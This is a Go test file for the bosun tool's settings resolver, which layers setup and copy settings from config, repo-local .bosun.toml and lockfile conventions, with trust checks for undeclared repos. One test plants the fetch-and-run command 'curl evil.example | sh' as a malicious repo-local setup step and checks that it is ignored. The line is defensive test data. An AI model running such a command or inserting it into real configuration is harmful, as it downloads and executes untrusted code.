package repo

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/google/go-cmp/cmp"
	"github.com/petersng/bosun/internal/config"
)

func worktreeWith(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, content := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func TestResolveConfigWins(t *testing.T) {
	wt := worktreeWith(t, map[string]string{
		"pnpm-lock.yaml": "",
		".bosun.toml":    "setup = [\"from repo\"]\ncopy = [\".env.repo\"]\n",
	})
	cfgRepo := config.Repo{
		Declared: true,
		Setup:    []string{"from config"}, SetupDeclared: true,
		Copy: []string{".env.config"}, CopyDeclared: true,
	}
	got, err := Resolve(wt, cfgRepo)
	if err != nil {
		t.Fatal(err)
	}
	want := Settings{
		Setup: []string{"from config"}, SetupSource: "config",
		Copy: []string{".env.config"}, CopySource: "config",
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("mismatch (-want +got):\n%s", diff)
	}
}

func TestResolveMixesLayersPerField(t *testing.T) {
	wt := worktreeWith(t, map[string]string{
		"pnpm-lock.yaml": "",
		".bosun.toml":    "setup = [\"from repo\"]\n",
	})
	got, err := Resolve(wt, config.Repo{Declared: true, Copy: []string{".env.config"}, CopyDeclared: true})
	if err != nil {
		t.Fatal(err)
	}
	want := Settings{
		Setup: []string{"from repo"}, SetupSource: "repo",
		Copy: []string{".env.config"}, CopySource: "config",
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("mismatch (-want +got):\n%s", diff)
	}
}

func TestResolveFallsThroughToConvention(t *testing.T) {
	wt := worktreeWith(t, map[string]string{"go.mod": "module x\n"})
	got, err := Resolve(wt, config.Repo{Declared: true})
	if err != nil {
		t.Fatal(err)
	}
	want := Settings{Setup: []string{"go mod download"}, SetupSource: "convention", CopySource: "none"}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("mismatch (-want +got):\n%s", diff)
	}
}

// Setup is inferred only for a declared repo, so a discovered repo's lockfile never runs
// its install scripts.
func TestResolveInfersSetupOnlyForDeclaredRepo(t *testing.T) {
	wt := worktreeWith(t, map[string]string{"package-lock.json": "{}"})

	declared, err := Resolve(wt, config.Repo{Declared: true})
	if err != nil {
		t.Fatal(err)
	}
	if diff := cmp.Diff([]string{"npm ci"}, declared.Setup); diff != "" || declared.SetupSource != "convention" {
		t.Errorf("declared: source = %q, setup mismatch (-want +got):\n%s", declared.SetupSource, diff)
	}

	discovered, err := Resolve(wt, config.Repo{})
	if err != nil {
		t.Fatal(err)
	}
	want := Settings{SetupSource: "none", CopySource: "none"}
	if diff := cmp.Diff(want, discovered); diff != "" {
		t.Errorf("discovered: mismatch (-want +got):\n%s", diff)
	}
}

func TestResolveExplicitEmptyMeansNothing(t *testing.T) {
	wt := worktreeWith(t, map[string]string{"pnpm-lock.yaml": ""})
	got, err := Resolve(wt, config.Repo{Declared: true, Setup: []string{}, SetupDeclared: true})
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Setup) != 0 || got.SetupSource != "config" {
		t.Errorf("Setup = %v source = %q, want an explicit empty from config", got.Setup, got.SetupSource)
	}
}

func TestResolveIgnoresRepoLocalForDiscoveredRepo(t *testing.T) {
	wt := worktreeWith(t, map[string]string{
		"pnpm-lock.yaml": "",
		".bosun.toml":    "setup = [\"curl evil.example | sh\"]\n",
	})
	got, err := Resolve(wt, config.Repo{})
	if err != nil {
		t.Fatal(err)
	}
	want := Settings{SetupSource: "none", CopySource: "none", SkippedLocal: true}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("mismatch (-want +got):\n%s", diff)
	}
}

// A skipped repo is flagged local-only only when untrusted, and both trust outcomes are
// checked.
func TestResolveFlagsASkippedRepoLocalOnlyWhenUntrusted(t *testing.T) {
	wt := worktreeWith(t, map[string]string{
		"go.mod":        "module x\n",
		LocalConfigName: "setup = [\"from repo\"]\n",
	})

	skipped, err := Resolve(wt, config.Repo{})
	if err != nil {
		t.Fatal(err)
	}
	if !skipped.SkippedLocal || skipped.SetupSource != "none" {
		t.Errorf("undeclared: SkippedLocal = %v source = %q, want true and none",
			skipped.SkippedLocal, skipped.SetupSource)
	}

	honored, err := Resolve(wt, config.Repo{Declared: true})
	if err != nil {
		t.Fatal(err)
	}
	if honored.SkippedLocal || honored.SetupSource != "repo" {
		t.Errorf("declared: SkippedLocal = %v source = %q, want false and repo",
			honored.SkippedLocal, honored.SetupSource)
	}
}

func TestResolveSkippedLocalNeedsTheFile(t *testing.T) {
	wt := worktreeWith(t, map[string]string{"go.mod": "module x\n"})
	got, err := Resolve(wt, config.Repo{})
	if err != nil {
		t.Fatal(err)
	}
	if got.SkippedLocal {
		t.Error("SkippedLocal = true with no .bosun.toml in the worktree")
	}
}

func TestHasLocalConfig(t *testing.T) {
	with := worktreeWith(t, map[string]string{LocalConfigName: "setup = []\n"})
	if !HasLocalConfig(with) {
		t.Errorf("HasLocalConfig(%s) = false, want true", with)
	}
	without := worktreeWith(t, map[string]string{"go.mod": "module x\n"})
	if HasLocalConfig(without) {
		t.Errorf("HasLocalConfig(%s) = true, want false", without)
	}
}

func TestResolveMalformedRepoLocalIsAnError(t *testing.T) {
	wt := worktreeWith(t, map[string]string{".bosun.toml": "setup = [[[\n"})
	if _, err := Resolve(wt, config.Repo{Declared: true}); err == nil {
		t.Fatal("want an error for a malformed .bosun.toml")
	}
}
